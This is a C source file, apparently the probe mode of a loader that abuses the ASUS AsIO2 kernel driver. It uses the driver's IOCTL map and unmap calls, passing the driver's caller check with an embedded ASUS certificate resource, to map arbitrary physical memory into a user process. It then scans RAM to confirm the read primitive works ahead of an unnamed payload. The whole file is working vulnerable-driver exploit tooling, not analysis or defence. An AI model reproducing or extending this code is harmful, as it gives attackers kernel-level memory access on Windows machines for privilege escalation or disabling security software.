/*
 * probe.c — direct AsIO2 map/unmap exerciser (loader --probe mode).
 * Requires the loader's own ASUSCERT resource (added at build time).
 * Tests the 40-byte map protocol at several sizes/addresses and prints
 * every status, so mapping failures are visible without the payload.
 */
#include <windows.h>
#include <stdio.h>
#include "../common/asio2_protocol.h"

static HANDLE g_dev;

static int probe_once(uint64_t bytes, uint64_t phys) {
    uint64_t req[5];
    req[0] = bytes; req[1] = phys; req[2] = 0; req[3] = 0; req[4] = 0;
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(g_dev, ASIO2_IOCTL_MAP, req, 40, req, 40, &ret, NULL);
    if (!ok) {
        printf("map  %6llu bytes @ 0x%04llX -> DeviceIoControl FAIL err=%lu\n",
               (unsigned long long)bytes, (unsigned long long)phys, GetLastError());
        return -1;
    }
    printf("map  %6llu bytes @ 0x%04llX -> h=%llX view=%llX obj=%llX\n",
           (unsigned long long)bytes, (unsigned long long)phys,
           (unsigned long long)req[2], (unsigned long long)req[3],
           (unsigned long long)req[4]);
    if (req[2] && req[3]) {
        volatile unsigned char* v = (volatile unsigned char*)req[3];
        unsigned char first = *v;
        printf("view first byte = 0x%02X\n", first);
        if (phys == 0x7FFE0030ull) {
            printf("KUSD SystemRoot = %c%c%c%c%c%c%c%c (expect C\\WINDOW)\n",
                   v[0], v[1], v[2], v[3], v[4], v[5], v[6], v[7]);
            printf("mapped hex: ");
            for (int i = 0; i < 16; i++) printf("%02x", v[i]);
            printf("\n");
            volatile unsigned char* va = (volatile unsigned char*)0x7FFE0030ull;
            printf("direct hex: ");
            for (int i = 0; i < 16; i++) printf("%02x", va[i]);
            printf("\n");
        }
        DWORD ret2 = 0;
        BOOL ok2 = DeviceIoControl(g_dev, ASIO2_IOCTL_UNMAP, req, 40, req, 40, &ret2, NULL);
        printf("unmap -> %s (ret=%lu)\n", ok2 ? "ok" : "FAIL", ret2);
        return 0;
    }
    return -2;
}

int run_probe(void) {
    g_dev = CreateFileW(L"\\\\.\\Asusgio2", GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING,
                        FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) {
        printf("probe: open failed err=%lu\n", GetLastError());
        return 1;
    }
    printf("probe: device opened\n");

    /* data-path proof: plant a unique pattern in our own memory, then find
       its physical page by scanning RAM through the driver */
    unsigned char* scratch = (unsigned char*)VirtualAlloc(NULL, 0x1000,
                                                          MEM_COMMIT | MEM_RESERVE,
                                                          PAGE_READWRITE);
    if (!scratch) { printf("probe: VirtualAlloc failed\n"); return 1; }
    const char* pat = "ROBRUN-FINDME-7788";
    memcpy(scratch, pat, 19);
    printf("probe: pattern planted at VA %p\n", (void*)scratch);

    uint64_t found = 0;
    uint64_t tops[2] = { 0xA0000000ull, 0x1000000000ull };
    uint64_t bots[2] = { 0x100000ull,  0x100000000ull };
    for (unsigned r = 0; r < 2 && !found; r++) {
        if (bots[r] >= tops[r]) continue;
        for (uint64_t base = bots[r]; base + 0x1000 < tops[r] && !found; base += 0x400000) {
            uint64_t cur = 0x400000ull;
            if (base + cur > tops[r]) cur = tops[r] - base;
            uint64_t req[5];
            req[0] = cur; req[1] = base; req[2] = 0; req[3] = 0; req[4] = 0;
            DWORD ret = 0;
            if (!DeviceIoControl(g_dev, ASIO2_IOCTL_MAP, req, 40, req, 40, &ret, NULL)
                || !req[3])
                continue;
            const unsigned char* view = (const unsigned char*)req[3];
            for (uint64_t off = 0; off + 0x1000 <= cur; off += 0x1000) {
                const unsigned char* pg = view + off;
                for (uint64_t k = 0; k + 19 <= 0x1000; k += 8) {
                    if (pg[k] == 'R' && pg[k+1] == 'O' && pg[k+2] == 'B' &&
                        pg[k+3] == 'R' && pg[k+4] == 'U' && pg[k+5] == 'N' &&
                        pg[k+6] == '-') {
                        char cmp[19];
                        memcpy(cmp, pg + k, 19);
                        if (memcmp(cmp, pat, 19) == 0) {
                            found = base + off + k;
                            break;
                        }
                    }
                }
                if (found) break;
            }
            DWORD ret2 = 0;
            DeviceIoControl(g_dev, ASIO2_IOCTL_UNMAP, req, 40, req, 40, &ret2, NULL);
        }
    }
    if (found)
        printf("probe: PATTERN FOUND at physical 0x%llX — data path PROVEN\n",
               (unsigned long long)found);
    else
        printf("probe: pattern NOT FOUND in RAM — data path broken\n");
    VirtualFree(scratch, 0, MEM_RELEASE);
    return 0;
}
